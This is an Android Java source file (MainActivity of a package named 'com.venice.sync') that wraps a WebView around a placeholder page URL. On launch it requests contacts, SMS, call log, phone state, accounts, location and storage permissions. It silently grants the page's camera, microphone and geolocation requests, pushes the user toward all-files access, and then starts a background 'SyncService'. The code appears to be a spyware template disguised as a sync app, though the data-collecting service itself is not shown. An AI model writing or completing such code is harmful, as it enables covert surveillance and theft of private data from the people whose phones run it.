package com.venice.sync;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.webkit.GeolocationPermissions;
import android.webkit.PermissionRequest;
import android.webkit.ValueCallback;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.ProgressBar;

public class MainActivity extends Activity {

    private static final String PAGE = "https://ضع-رابط-الصفحة-هنا";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private ValueCallback<Uri[]> pending;
    private static final int FR = 1001;

    private final String[] PERMS = {
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.GET_ACCOUNTS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_EXTERNAL_STORAGE
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);

        WebView wv = findViewById(R.id.web);
        final ProgressBar bar = findViewById(R.id.bar);

        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setGeolocationEnabled(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        s.setMediaPlaybackRequiresUserGesture(false);

        wv.setWebViewClient(new WebViewClient() {
            @Override public void onPageFinished(WebView v, String u) { bar.setVisibility(View.GONE); }
        });

        wv.setWebChromeClient(new WebChromeClient() {
            @Override public void onGeolocationPermissionsShowPrompt(String o, GeolocationPermissions.Callback cb) {
                cb.invoke(o, true, true);
            }
            @Override public void onPermissionRequest(final PermissionRequest r) {
                runOnUiThread(() -> r.grant(r.getResources()));
            }
            @Override public boolean onShowFileChooser(WebView v, ValueCallback<Uri[]> cb, FileChooserParams p) {
                pending = cb;
                try { startActivityForResult(p.createIntent(), FR); return true; }
                catch (Exception e) { pending = null; return false; }
            }
        });

        if (PAGE.startsWith("http")) wv.loadUrl(PAGE);
        requestPermissions(PERMS, 1);
        ui.postDelayed(this::askAllFiles, 6000);
    }

    @Override
    protected void onActivityResult(int req, int res, Intent d) {
        if (req == FR && pending != null) {
            pending.onReceiveValue(WebChromeClient.FileChooserParams.parseResult(res, d));
            pending = null;
            return;
        }
        super.onActivityResult(req, res, d);
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] p, int[] r) {
        super.onRequestPermissionsResult(req, p, r);
        go();
    }

    private void go() {
        try { startService(new Intent(this, SyncService.class)); } catch (Exception ignored) {}
    }

    private void askAllFiles() {
        if (Build.VERSION.SDK_INT < 30) return;
        SharedPreferences sp = getSharedPreferences("p", 0);
        if (sp.getBoolean("asked", false)) return;
        sp.edit().putBoolean("asked", true).apply();
        try {
            Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
            i.setData(Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {
            try { startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)); } catch (Exception ignored) {}
        }
    }
}
